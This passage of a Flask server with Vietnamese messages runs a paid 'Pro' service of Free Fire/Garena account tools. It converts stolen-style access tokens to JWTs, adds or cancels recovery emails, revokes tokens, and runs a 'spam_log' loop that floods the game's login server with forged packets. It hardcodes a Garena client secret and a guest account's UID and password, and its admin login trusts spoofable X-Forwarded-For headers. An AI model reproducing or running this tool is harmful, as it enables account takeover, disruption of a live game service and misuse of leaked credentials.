        usage[username]['is_pro'] = True
        save_usage(usage)
        
        users = load_users()
        if username in users:
            users[username]['is_pro'] = True
            save_users(users)
        
        return jsonify({'success': True, 'message': 'Đã nâng cấp lên gói Pro'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/admin/stats', methods=['GET'])
def admin_stats():
    try:
        if not admin_is_authenticated():
            return jsonify({'success': False, 'error': 'Unauthorized'})
        
        users = load_users()
        total_users = len(users)
        pro_users = sum(1 for u in users.values() if u.get('is_pro', False))
        usage = load_usage()
        total_ban7 = sum(u.get('ban7', 0) for u in usage.values())
        total_spam_log = sum(u.get('spam_log', 0) for u in usage.values())
        visits = firebase_get('visits')
        today = datetime.now().strftime('%Y-%m-%d')
        visits_today = visits.get(today, 0) if visits else 0
        
        return jsonify({
            'success': True,
            'stats': {
                'total_users': total_users,
                'pro_users': pro_users,
                'free_users': total_users - pro_users,
                'total_ban7': total_ban7,
                'total_spam_log': total_spam_log,
                'visits_today': visits_today
            }
        })
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/admin/users', methods=['GET'])
def admin_users():
    try:
        if not admin_is_authenticated():
            return jsonify({'success': False, 'error': 'Unauthorized'})
        
        usage = load_usage()
        users = load_users()
        users_list = []
        for uname, udata in users.items():
            uusage = usage.get(uname, {'ban7': 0, 'spam_log': 0, 'is_pro': False})
            users_list.append({
                'username': uname,
                'email': udata.get('email', ''),
                'is_pro': udata.get('is_pro', False) or uusage.get('is_pro', False),
                'is_admin': udata.get('is_admin', False),
                'created_at': udata.get('created_at', ''),
                'ban7_usage': uusage.get('ban7', 0),
                'spam_log_usage': uusage.get('spam_log', 0)
            })
        return jsonify({'success': True, 'users': users_list})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/admin/user/<username>', methods=['GET', 'PUT', 'DELETE'])
def admin_user(username):
    try:
        if not admin_is_authenticated():
            return jsonify({'success': False, 'error': 'Unauthorized'})
        
        users = load_users()
        
        if request.method == 'GET':
            if username not in users:
                return jsonify({'success': False, 'error': 'User not found'})
            usage = load_usage()
            uusage = usage.get(username, {'ban7': 0, 'spam_log': 0, 'is_pro': False})
            return jsonify({
                'success': True,
                'user': {
                    'username': username,
                    'email': users[username].get('email', ''),
                    'is_pro': users[username].get('is_pro', False) or uusage.get('is_pro', False),
                    'is_admin': users[username].get('is_admin', False),
                    'created_at': users[username].get('created_at', ''),
                    'ban7_usage': uusage.get('ban7', 0),
                    'spam_log_usage': uusage.get('spam_log', 0)
                }
            })
        
        elif request.method == 'PUT':
            data = request.json
            if username not in users:
                return jsonify({'success': False, 'error': 'User not found'})
            
            if 'email' in data:
                users[username]['email'] = data['email']
            if 'password' in data:
                users[username]['password'] = hashlib.sha256(data['password'].encode()).hexdigest()
            if 'is_pro' in data:
                users[username]['is_pro'] = data['is_pro']
                usage = load_usage()
                if username not in usage:
                    usage[username] = {'ban7': 0, 'spam_log': 0, 'is_pro': False}
                usage[username]['is_pro'] = data['is_pro']
                save_usage(usage)
            if 'is_admin' in data:
                users[username]['is_admin'] = data['is_admin']
            
            save_users(users)
            return jsonify({'success': True, 'message': 'User updated successfully'})
        
        elif request.method == 'DELETE':
            if username not in users:
                return jsonify({'success': False, 'error': 'User not found'})
            
            del users[username]
            save_users(users)
            usage = load_usage()
            if username in usage:
                del usage[username]
                save_usage(usage)
            return jsonify({'success': True, 'message': 'User deleted successfully'})
    
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/admin/feature_toggle', methods=['POST'])
def admin_feature_toggle():
    try:
        if not admin_is_authenticated():
            return jsonify({'success': False, 'error': 'Unauthorized'})
        
        data = request.json
        feature = data.get('feature')
        enabled = data.get('enabled', True)
        
        features = firebase_get('features') or {}
        features[feature] = enabled
        firebase_set('features', features)
        
        return jsonify({'success': True, 'message': f'Feature {feature} {"enabled" if enabled else "disabled"}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/admin/login', methods=['POST'])
def admin_login_api():
    try:
        data = request.json
        username = data.get('username')
        password = data.get('password')
        
        if not username or not password:
            return jsonify({'success': False, 'error': 'Username và password là bắt buộc'})
        
        client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
        now = time.time()
        attempts = [stamp for stamp in ADMIN_LOGIN_ATTEMPTS.get(client_ip, []) if now - stamp < ADMIN_LOCKOUT_SECONDS]
        ADMIN_LOGIN_ATTEMPTS[client_ip] = attempts
        if len(attempts) >= ADMIN_MAX_ATTEMPTS:
            return jsonify({'success': False, 'error': 'Quá nhiều lần đăng nhập sai. Vui lòng thử lại sau 10 phút.'}), 429
        local_user = load_local_users().get(username, {})
        valid_admin = username == ADMIN_USERNAME and hashlib.sha256(password.encode()).hexdigest() == admin_password_hash()
        valid_admin = valid_admin or (local_user.get('is_admin') and local_user.get('password') == hashlib.sha256(password.encode()).hexdigest())
        if valid_admin:
            ADMIN_LOGIN_ATTEMPTS.pop(client_ip, None)
            record_login_event(username, True, 'admin_login_api')
            session['admin_logged_in'] = True
            session['admin_username'] = username
            session['admin_role'] = 'super_admin' if username == ADMIN_USERNAME else 'admin'
            session['admin_session_epoch'] = load_local_store().get('settings', {}).get('admin_session_epoch', 0)
            return jsonify({'success': True, 'message': 'Đăng nhập thành công'})
        else:
            client_ip = request.headers.get('X-Forwarded-For', request.remote_addr)
            attempts = ADMIN_LOGIN_ATTEMPTS.get(client_ip, [])
            ADMIN_LOGIN_ATTEMPTS[client_ip] = [stamp for stamp in attempts if time.time() - stamp < ADMIN_LOCKOUT_SECONDS] + [time.time()]
            record_login_event(username, False, 'invalid_admin_credentials')
            return jsonify({'success': False, 'error': 'Username hoặc password không đúng'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/admin/password', methods=['POST'])
def admin_change_password():
    if not admin_is_authenticated() or current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền đổi mật khẩu'}), 403
    payload = request.get_json(silent=True) or {}
    current = str(payload.get('current_password', ''))
    new_password = str(payload.get('new_password', ''))
    if hashlib.sha256(current.encode()).hexdigest() != admin_password_hash():
        return jsonify({'success': False, 'error': 'Mật khẩu hiện tại không đúng'}), 400
    if len(new_password) < 8:
        return jsonify({'success': False, 'error': 'Mật khẩu mới phải có ít nhất 8 ký tự'}), 400
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        data.setdefault('settings', {})['admin_password_hash'] = hashlib.sha256(new_password.encode()).hexdigest()
        save_local_store(data)
    record_admin_action('admin_password_changed')
    return jsonify({'success': True, 'message': 'Đã đổi mật khẩu Admin'})

@app.route('/api/admin/sessions/revoke', methods=['POST'])
def admin_revoke_sessions():
    if not admin_is_authenticated() or current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền thu hồi phiên'}), 403
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        settings = data.setdefault('settings', {})
        settings['admin_session_epoch'] = settings.get('admin_session_epoch', 0) + 1
        save_local_store(data)
    session.clear()
    return jsonify({'success': True, 'message': 'Đã đăng xuất mọi phiên Admin'})

@app.route('/api/admin/api-key', methods=['POST'])
def admin_rotate_api_key():
    if not admin_is_authenticated() or current_admin_role() != 'super_admin':
        return jsonify({'success': False, 'error': 'Chỉ Super Admin mới có quyền tạo API key'}), 403
    api_key = secrets.token_urlsafe(36)
    with LOCAL_USERS_LOCK:
        data = load_local_store()
        data.setdefault('settings', {})['admin_api_key_hash'] = hashlib.sha256(api_key.encode()).hexdigest()
        save_local_store(data)
    record_admin_action('admin_api_key_rotated')
    return jsonify({'success': True, 'api_key': api_key, 'message': 'API key mới chỉ hiển thị một lần'})

@app.route('/api/admin/security-scan', methods=['GET'])
def admin_security_scan():
    if not admin_is_authenticated():
        return jsonify({'success': False, 'error': 'Unauthorized'}), 401
    findings = []
    patterns = [r'(?i)(?:token|secret|password|api[_-]?key)\s*=\s*["\'][^"\']{12,}["\']']
    for filename in ('app.py', 'dashboard.html', 'tools.html'):
        path = os.path.join(app.root_path, filename)
        try:
            with open(path, 'r', encoding='utf-8') as file:
                for line_number, line in enumerate(file, 1):
                    if any(re.search(pattern, line) for pattern in patterns):
                        findings.append({'file': filename, 'line': line_number, 'message': 'Có giá trị hardcoded cần kiểm tra'})
        except OSError:
            continue
    return jsonify({'success': True, 'findings': findings})

@app.route('/api/admin/logout', methods=['POST'])
def admin_logout():
    try:
        session.pop('admin_logged_in', None)
        session.pop('admin_authenticated', None)
        session.pop('admin_username', None)
        session.pop('admin_role', None)
        return jsonify({'success': True, 'message': 'Đăng xuất thành công'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

cached_lookup_tokens = {}

def get_lookup_access_token(account: str):
    url = "https://ffmconnect.live.gop.garenanow.com/oauth/guest/token/grant"
    payload = account + "&response_type=token&client_type=2&client_secret=2ee44819e9b4598845141067b281621874d0d5d7af9d8f7e00c1e54715b7d1e3&client_id=100067"
    headers = {
        'User-Agent': "Dalvik/2.1.0 (Linux; U; Android 13; CPH2095 Build/RKQ1.211119.001)", 
        'Connection': "Keep-Alive", 
        'Accept-Encoding': "gzip", 
        'Content-Type': "application/x-www-form-urlencoded"
    }
    resp = requests.post(url, data=payload, headers=headers, timeout=10)
    if resp.status_code != 200:
        raise Exception(f"Không lấy được token tra cứu (HTTP {resp.status_code})")
    data = resp.json()
    access_token = data.get("access_token", "0")
    if access_token == "0":
        raise Exception("API token tra cứu không trả về access token")
    return access_token, data.get("open_id", "0")

def get_lookup_token_info(region: str):
    info = cached_lookup_tokens.get(region)
    if info and time.time() < info['expires_at']:
        return info['token'], info['server_url']
    
    account = "uid=5206080075&password=EBBDA2E490024A422713FE41114EA0FE4DB3C2EB5AF95B474B34BD7AC787CB27"
    access_token, _ = get_lookup_access_token(account)
    open_id, platform = inspect_token(access_token)
    
    headers = {
        'X-Unity-Version': '2018.4.11f1', 'ReleaseVersion': "OB53",
        'Content-Type': 'application/x-www-form-urlencoded', 'X-GA': 'v1 1',
        'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 7.1.2; ASUS_Z01QD Build/QKQ1.190825.002)',
        'Connection': 'Keep-Alive'
    }
    enc = aes_encrypt(build_login_payload(open_id, access_token, platform))
    resp = None
    last_status = None
    for host in ("loginbp.ggpolarbear.com", "loginbp.ggblueshark.com"):
        try:
            candidate = requests.post(
                f"https://{host}/MajorLogin",
                headers={**headers, 'Host': host},
                data=enc,
                verify=False,
                timeout=10
            )
            if candidate.status_code == 200:
                resp = candidate
                break
            last_status = candidate.status_code
            if candidate.status_code not in (502, 503, 504):
                break
        except requests.RequestException as error:
            last_status = str(error)

    if resp is None:
        raise Exception(f"MajorLogin tạm thời không khả dụng ({last_status}). Vui lòng thử lại sau.")
        
    content = resp.content
    jwt_token = None
    server_url = None
    
    for data_to_parse in [content, (lambda: (aes_decrypt(content) if len(content)%16==0 else b""))()]:
        if not data_to_parse: continue
        parsed = parse_proto(data_to_parse)
        token = parsed.get(8)
        if isinstance(token, list): token = token[0]
        if token:
            if isinstance(token, bytes): token = token.decode('utf-8', 'ignore')
            jwt_token = token
            host = parsed.get(10)
            if isinstance(host, list): host = host[0]
            if isinstance(host, bytes): host = host.decode('utf-8', 'ignore')
            server_url = host
            break
            
    if not jwt_token:
        raise Exception("Không parse được JWT từ MajorLogin cho Tra Cứu")
        
    cached_lookup_tokens[region] = {
        'token': f"Bearer {jwt_token}",
        'server_url': server_url,
        'expires_at': time.time() + 25200
    }
    return cached_lookup_tokens[region]['token'], server_url

@app.route('/api/lookup_account', methods=['POST'])
def lookup_account():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Bạn cần đăng nhập để sử dụng tính năng này'})

        data = request.json
        uid_str = str(data.get('uid', '')).strip()
        region = data.get('region', 'VN')

        if not uid_str:
            return jsonify({'success': False, 'error': 'UID là bắt buộc'})

        req = main_pb2.GetPlayerPersonalShow()
        json_format.ParseDict({'a': int(uid_str), 'b': 7}, req)
        proto_bytes = req.SerializeToString()
        data_enc = aes_encrypt(proto_bytes)
        token, server = get_lookup_token_info(region)
        
        if not server or server == "0":
            return jsonify({'success': False, 'error': 'Đăng nhập lấy token tra cứu thất bại'})
            
        if not server.startswith("http://") and not server.startswith("https://"):
            server = f"https://{server}"
        
        headers = {
            'User-Agent': "Dalvik/2.1.0 (Linux; U; Android 13; CPH2095 Build/RKQ1.211119.001)", 
            'Connection': "Keep-Alive", 
            'Accept-Encoding': "gzip", 
            'Content-Type': "application/octet-stream", 
            'Expect': "100-continue", 
            'Authorization': token, 
            'X-Unity-Version': "2018.4.11f1", 
            'X-GA': "v1 1", 
            'ReleaseVersion': "OB53"
        }
        
        full_url = server.rstrip("/") + "/GetPlayerPersonalShow"
        resp = requests.post(full_url, data=data_enc, headers=headers, timeout=15)
        
        if resp.status_code != 200:
            return jsonify({'success': False, 'error': f'Lỗi API Free Fire: {resp.status_code}'})
            
        info_pb = AccountPersonalShow_pb2.AccountPersonalShowInfo()
        info_pb.ParseFromString(resp.content)
        data_dict = json_format.MessageToDict(info_pb)
        return jsonify({'success': True, 'data': data_dict})

    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/check_recovery_email', methods=['POST'])
def check_recovery_email():
    try:
        pro_err = require_pro('check_recovery_email')
        if pro_err:
            return pro_err
        data = request.json
        access_token = data.get('access_token')
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token is required'})
        
        url = "https://100067.connect.garena.com/game/account_security/bind:get_bind_info"
        resp = requests.get(url, params={'app_id': "100067", 'access_token': access_token}, headers=GARENA_HEADERS)
        if resp.status_code == 200:
            data = resp.json()
            email = data.get("email", "")
            email_to_be = data.get("email_to_be", "")
            countdown = data.get("request_exec_countdown", 0)
            
            result = {
                'success': True,
                'email': email,
                'email_to_be': email_to_be,
                'countdown': convert_time(countdown),
                'status': 'Đã xác minh' if email else ('Đang chờ' if email_to_be else 'Không có')
            }
            return jsonify(result)
        else:
            return jsonify({'success': False, 'error': f'API Error: {resp.status_code}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})
        
@app.route('/api/check_platforms', methods=['POST'])
def check_platforms():
    try:
        pro_err = require_pro('check_platforms')
        if pro_err:
            return pro_err
        data = request.json
        access_token = data.get('access_token')
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token is required'})
        
        url = "https://100067.connect.garena.com/bind/app/platform/info/get"
        resp = requests.get(url, params={'access_token': access_token}, headers=GARENA_HEADERS)
        if resp.status_code not in [200, 201]:
            return jsonify({'success': False, 'error': 'Failed to fetch platform data'})
        
        platform_names = {3:"Facebook", 8:"Gmail", 10:"Apple", 5:"VK", 11:"Twitter (X)", 7:"Huawei"}
        data = resp.json()
        bounded = data.get("bounded_accounts", [])
        available = data.get("available_platforms", [])
        
        bounded_list = []
        for acc in bounded:
            try:
                platform = acc.get('platform')
                ui = acc.get('user_info', {})
                email = ui.get('email', '')
                nick  = ui.get('nickname', '')
                if platform in platform_names:
                    bounded_list.append({
                        'platform': platform_names[platform],
                        'email': email,
                        'nickname': nick
                    })
            except: continue
        
        main_platform = "Unknown"
        for pid, name in platform_names.items():
            if pid not in available:
                main_platform = name
                break
        
        return jsonify({
            'success': True,
            'bounded': bounded_list,
            'main_platform': main_platform
        })
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/cancel_recovery_email', methods=['POST'])
def cancel_recovery_email():
    try:
        pro_err = require_pro('cancel_recovery_email')
        if pro_err:
            return pro_err
        data = request.json
        access_token = data.get('access_token')
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token is required'})
        
        url = "https://100067.connect.garena.com/game/account_security/bind:cancel_request"
        resp = requests.post(url, data={'app_id': "100067", 'access_token': access_token}, headers=GARENA_HEADERS)
        if resp.status_code == 200:
            return jsonify({'success': True, 'message': 'Huỷ mail khôi phục thành công'})
        else:
            return jsonify({'success': False, 'error': 'Không có mail nào đang chờ!'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/revoke_token', methods=['POST'])
def revoke_token():
    try:
        pro_err = require_pro('revoke_token')
        if pro_err:
            return pro_err
        data = request.json
        access_token = data.get('access_token')
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token is required'})
        
        resp = requests.get(f"https://100067.connect.garena.com/oauth/logout?access_token={access_token}")
        if resp.text.strip() == '{"result":0}':
            return jsonify({'success': True, 'message': 'Token revoked'})
        else:
            return jsonify({'success': False, 'error': resp.text})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/eat_to_access', methods=['POST'])
def eat_to_access_api():
    try:
        pro_err = require_pro('eat_to_access')
        if pro_err:
            return pro_err
        data = request.json
        raw = data.get('eat_token')
        if not raw:
            return jsonify({'success': False, 'error': 'EAT token is required'})
        
        eat = extract_eat_from_input(raw)
        if not eat:
            return jsonify({'success': False, 'error': 'Could not extract EAT token'})
        
        access = eat_to_access(eat)
        if access:
            return jsonify({'success': True, 'access_token': access})
        else:
            return jsonify({'success': False, 'error': 'Could not get Access Token'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/eat_to_jwt', methods=['POST'])
def eat_to_jwt_api():
    try:
        pro_err = require_pro('eat_to_jwt')
        if pro_err:
            return pro_err
        data = request.json
        raw = data.get('eat_token')
        if not raw:
            return jsonify({'success': False, 'error': 'EAT token is required'})
        
        eat = extract_eat_from_input(raw)
        if not eat:
            return jsonify({'success': False, 'error': 'Could not extract EAT token'})
        
        access = eat_to_access(eat)
        if not access:
            return jsonify({'success': False, 'error': 'Could not get Access Token'})
        
        open_id, platform = inspect_token(access)
        jwt, _, _ = do_major_login(open_id, access, platform)
        dec = decode_jwt(jwt)
        return jsonify({
            'success': True,
            'jwt_token': jwt,
            'decoded': dec
        })
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/access_to_jwt', methods=['POST'])
def access_to_jwt_api():
    try:
        pro_err = require_pro('access_to_jwt')
        if pro_err:
            return pro_err
        data = request.json
        access_token = data.get('access_token')
        if not access_token:
            return jsonify({'success': False, 'error': 'Access token is required'})
        
        open_id, platform = inspect_token(access_token)
        jwt, _, _ = do_major_login(open_id, access_token, platform)
        dec = decode_jwt(jwt)
        return jsonify({
            'success': True,
            'jwt_token': jwt,
            'decoded': dec
        })
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/add_recovery_email', methods=['POST'])
def add_recovery_email():
    try:
        pro_err = require_pro('add_recovery_email')
        if pro_err:
            return pro_err
        data = request.json
        email = data.get('email')
        access_token = data.get('access_token')
        otp = data.get('otp')
        security_code = data.get('security_code')
        verifier_token = data.get('verifier_token')
        
        if not all([email, access_token, security_code]) or (not otp and not verifier_token):
            return jsonify({'success': False, 'error': 'All fields are required'})
        
        if len(security_code) != 6 or not security_code.isdigit():
            return jsonify({'success': False, 'error': 'Security code must be 6 digits'})
        
        if not verifier_token:
            vr = verify_otp(otp, email, access_token)
            if vr.status_code != 200:
                return jsonify({'success': False, 'error': 'OTP verification failed'})
            verifier_token = vr.json().get("verifier_token")
            if not verifier_token:
                return jsonify({'success': False, 'error': 'No verifier token'})
        
        cancel_request(access_token)
        
        hashed_password = hashlib.sha256(security_code.encode('utf-8')).hexdigest().upper()
        url = "https://100067.connect.garena.com/game/account_security/bind:create_bind_request"
        data = {
            "app_id": "100067",
            "access_token": access_token,
            "verifier_token": verifier_token,
            "secondary_password": hashed_password,
            "email": email
        }
        br = requests.post(url, data=data, headers=GARENA_HEADERS)
        
        if br.status_code == 200:
            return jsonify({'success': True, 'message': f'Email {email} added successfully'})
        else:
            return jsonify({'success': False, 'error': br.text})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/spam_log', methods=['POST'])
def spam_log():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Bạn cần đăng nhập để sử dụng tính năng này'})

        username = session.get('username')
        limit_error = check_daily_limit(username, 'spam_log')
        if limit_error:
            return jsonify({'success': False, 'error': limit_error}), 429
        data = request.json
        action = data.get('action', 'start')

        # Kiểm tra PRO
        is_pro = check_tool_pro(username, 'spam_log')
        if not is_pro:
            return jsonify({
                'success': False,
                'error': 'Tính năng này yêu cầu quyền hạn PRO! Vui lòng nâng cấp tài khoản.'
            })

        if action == 'start':
            access_token = data.get('access_token')
            interval = int(data.get('interval', 500))
            duration_ms = int(data.get('duration_ms', 10000))

            if not access_token:
                return jsonify({'success': False, 'error': 'Vui lòng cung cấp Access Token'})

            # Check if already running
            if username in active_spams and active_spams[username]['status'] == 'running':
                s = active_spams[username]
                return jsonify({
                    'success': True,
                    'status': 'running',
                    'ip': s['ip'],
                    'port': s['port'],
                    'sent': s['sent'],
                    'ok': s['ok'],
                    'fail': s['fail'],
                    'at': s['at']
                })

            try:
                open_id, platform = spam_inspect_token(access_token)
                
                jwt_token, key, iv, timestamp, server_url, payload_bytes = spam_major_login(open_id, access_token, platform)
                online_ip, online_port, whisper_ip, whisper_port = spam_get_login_data(server_url, payload_bytes, jwt_token)
                packet = spam_build_login_packet(jwt_token, key, iv, timestamp)

                end_time = time.time() + (duration_ms / 1000.0)
                stop_event = threading.Event()

                active_spams[username] = {
                    'at': access_token,
                    'stop_event': stop_event,
                    'status': 'running',
                    'sent': 0,
                    'ok': 0,
                    'fail': 0,
                    'ip': online_ip,
                    'port': online_port,
                    'end_time': end_time,
                    'packet': packet,
                    'interval': interval,
                    'total_ms': duration_ms
                }

                thread = threading.Thread(
                    target=spam_loop,
                    args=(username, online_ip, online_port, packet, interval, end_time, stop_event)
                )
                thread.daemon = True
                thread.start()

                save_spam_cache(active_spams)
                update_user_usage(username, 'spam_log')

                return jsonify({
                    'success': True,
                    'status': 'started',
                    'ip': online_ip,
                    'port': online_port,
                    'end_time': end_time
                })

            except Exception as e:
                return jsonify({'success': False, 'error': str(e)})

        elif action == 'stop':
            cache = load_spam_cache()
            if str(username) in cache:
                del cache[str(username)]
                try:
                    with open(SPAM_CACHE_FILE, 'w', encoding='utf-8') as f:
                        json.dump(cache, f, ensure_ascii=False, indent=2)
                except:
                    pass

            if username in active_spams:
                active_spams[username]['stop_event'].set()
                active_spams[username]['status'] = 'stopped'
                del active_spams[username]
                return jsonify({'success': True, 'message': 'Đã dừng và xóa tiến trình thành công'})

            return jsonify({'success': False, 'error': 'Không có tiến trình nào đang chạy cho tài khoản này'})

        else:
            return jsonify({'success': False, 'error': 'Hành động không hợp lệ'})

    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/spam_status', methods=['GET'])
def spam_status():
    try:
        if 'authenticated' not in session or not session['authenticated']:
            return jsonify({'success': False, 'error': 'Chưa xác thực'})

        username = session.get('username')

        # Check cache for resurrection if server crashed
        if username not in active_spams:
            cache = load_spam_cache()
            c_item = cache.get(str(username))
            if c_item and c_item.get('status') == 'running' and c_item.get('end_time', 0) > time.time():
                stop_event = threading.Event()
                pkt_data = c_item.get('packet')
                if pkt_data:
                    try:
                        pkt_data = bytes.fromhex(pkt_data)
                    except:
                        pass

                active_spams[username] = {
                    'at': c_item.get('at'),
                    'stop_event': stop_event,
                    'status': 'running',
                    'sent': c_item.get('sent', 0),
                    'ok': c_item.get('ok', 0),
                    'fail': c_item.get('fail', 0),
                    'ip': c_item.get('ip'),
                    'port': c_item.get('port'),
                    'end_time': c_item.get('end_time'),
                    'packet': pkt_data,
                    'interval': c_item.get('interval', 500),
                    'total_ms': c_item.get('total_ms', 10000)
                }

                thread = threading.Thread(
                    target=spam_loop,
                    args=(username, c_item.get('ip'), c_item.get('port'), pkt_data, c_item.get('interval'), c_item.get('end_time'), stop_event)
                )
                thread.daemon = True
                thread.start()

        if username not in active_spams:
            return jsonify({'success': True, 'status': 'idle'})

        s = active_spams[username]
        save_spam_cache(active_spams)

        return jsonify({
            'success': True,
            'status': s['status'],
            'sent': s['sent'],
            'ok': s['ok'],
            'fail': s['fail'],
            'ip': s['ip'],
            'port': s['port'],
            'total_ms': s.get('total_ms', 10000),
            'remaining_ms': max(0, int((s['end_time'] - time.time()) * 1000))
        })

    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/task_status/<task_id>', methods=['GET'])
def task_status(task_id):
    try:
        task = get_task_status(task_id)
        if not task:
            return jsonify({'success': False, 'error': 'Không tìm thấy tác vụ'})
        return jsonify({'success': True, 'task': task})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/long_bio', methods=['POST'])
def long_bio():
    try:
        pro_err = require_pro('long_bio')
        if pro_err:
            return pro_err
        data = request.json
        jwt_token = data.get('jwt_token')
        bio_text = data.get('bio_text')
        method = data.get('method', 'jwt')
        access_token = data.get('access_token')
        uid = data.get('uid')
        password = data.get('password')
        
        if not bio_text:
            return jsonify({'success': False, 'error': 'Nội dung tiểu sử là bắt buộc'})
        
        if method == 'access':
            if not access_token:
                return jsonify({'success': False, 'error': 'Vui lòng cung cấp Access Token'})
            open_id, platform = inspect_token(access_token)
            jwt_token, _, _ = do_major_login(open_id, access_token, platform)
        elif method == 'guest':
            if not uid or not password:
                return jsonify({'success': False, 'error': 'UID và mật khẩu là bắt buộc'})
            open_id, at = guest_get_access(uid, password)
            if not open_id or not at:
                return jsonify({'success': False, 'error': 'Đăng nhập khách thất bại'})
            jwt_token, _, _ = do_major_login(open_id, at, 4)
        elif method == 'jwt':
            if not jwt_token:
                return jsonify({'success': False, 'error': 'Vui lòng cung cấp JWT Token'})
        else:
            return jsonify({'success': False, 'error': 'Phương thức không hợp lệ'})
        
        pl = bytearray()
        pl += _int_field(2, 17)
        pl += _str_field(5, b'')
        pl += _str_field(6, b'')
        pl += _str_field(8, bio_text)
        pl += _int_field(9, 1)
        pl += _str_field(11, b'')
        pl += _str_field(12, b'')
        enc = aes_encrypt(bytes(pl))
        
        headers = {
            "Expect": "100-continue",
            "X-Unity-Version": "2018.4.11f1",
            "X-GA": "v1 1",
            "ReleaseVersion": "OB53",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 11; SM-A305F Build/RP1A.200720.012)",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip",
            "Authorization": f"Bearer {jwt_token}"
        }
        
        r = requests.post("https://clientbp.ggpolarbear.com/UpdateSocialBasicInfo", 
                         headers=headers, data=enc, timeout=20, verify=True)
        
        if r.status_code == 200:
            return jsonify({'success': True, 'message': 'Cập nhật tiểu sử thành công'})
        elif r.status_code == 401:
            return jsonify({'success': False, 'error': 'JWT không hợp lệ hoặc đã hết hạn'})
        else:
            return jsonify({'success': False, 'error': f'Lỗi máy chủ: {r.status_code}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/send_otp_add_recovery', methods=['POST'])
def send_otp_add_recovery():
    try:
        pro_err = require_pro('add_recovery_email')
        if pro_err:
            return pro_err
        data = request.json
        email = data.get('email', '').strip()
        access_token = data.get('access_token', '').strip()
        
        if not email or not access_token:
            return jsonify({'success': False, 'error': 'Email và Access Token là bắt buộc'})
        
        resp = send_otp(email, access_token)
        if not resp:
            return jsonify({'success': False, 'error': 'Không thể kết nối đến máy chủ Garena'})

        res_text = resp.text.replace(" ", "")
        if '"result":0' in res_text:
            return jsonify({'success': True, 'message': 'Mã OTP đã được gửi'})
        else:
            try:
                err_data = resp.json()
                error_msg = err_data.get('error', resp.text)
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {error_msg}'})
            except:
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {resp.text}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/verify_otp_add_recovery', methods=['POST'])
def verify_otp_add_recovery():
    try:
        pro_err = require_pro('add_recovery_email')
        if pro_err:
            return pro_err
        data = request.json
        email = data.get('email')
        access_token = data.get('access_token')
        otp = data.get('otp')
        
        if not all([email, access_token, otp]):
            return jsonify({'success': False, 'error': 'Email, Access Token và OTP là bắt buộc'})
        
        vr = verify_otp(otp, email, access_token)
        if vr.status_code != 200:
            return jsonify({'success': False, 'error': 'Xác thực OTP thất bại'})
        
        verifier_token = vr.json().get("verifier_token")
        if not verifier_token:
            return jsonify({'success': False, 'error': 'Không tìm thấy Verifier Token'})
        
        return jsonify({'success': True, 'message': 'Xác thực OTP thành công', 'verifier_token': verifier_token})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/send_otp_unbind', methods=['POST'])
def send_otp_unbind():
    try:
        pro_err = require_pro('unbind_email')
        if pro_err:
            return pro_err
        data = request.json
        email = data.get('email', '').strip()
        access_token = data.get('access_token', '').strip()
        
        if not email or not access_token:
            return jsonify({'success': False, 'error': 'Email và Access Token là bắt buộc'})
        
        resp = send_otp(email, access_token)
        if not resp:
            return jsonify({'success': False, 'error': 'Không thể kết nối đến máy chủ Garena'})
            
        res_text = resp.text.replace(" ", "")
        if '"result":0' in res_text:
            return jsonify({'success': True, 'message': 'Mã OTP đã gửi đến email của bạn'})
        else:
            try:
                err_data = resp.json()
                error_msg = err_data.get('error', resp.text)
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {error_msg}'})
            except:
                return jsonify({'success': False, 'error': f'Gửi OTP thất bại: {resp.text}'})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/send_otp_change_old', methods=['POST'])
def send_otp_change_old():
    try:
        data = request.json
        old_email = data.get('old_email', '').strip()
        access_token = data.get('access_token', '').strip()
        
        if not old_email or not access_token:
            return jsonify({'success': False, 'error': 'Email cũ và Access Token là bắt buộc'})
        
        resp = send_otp(old_email, access_token)
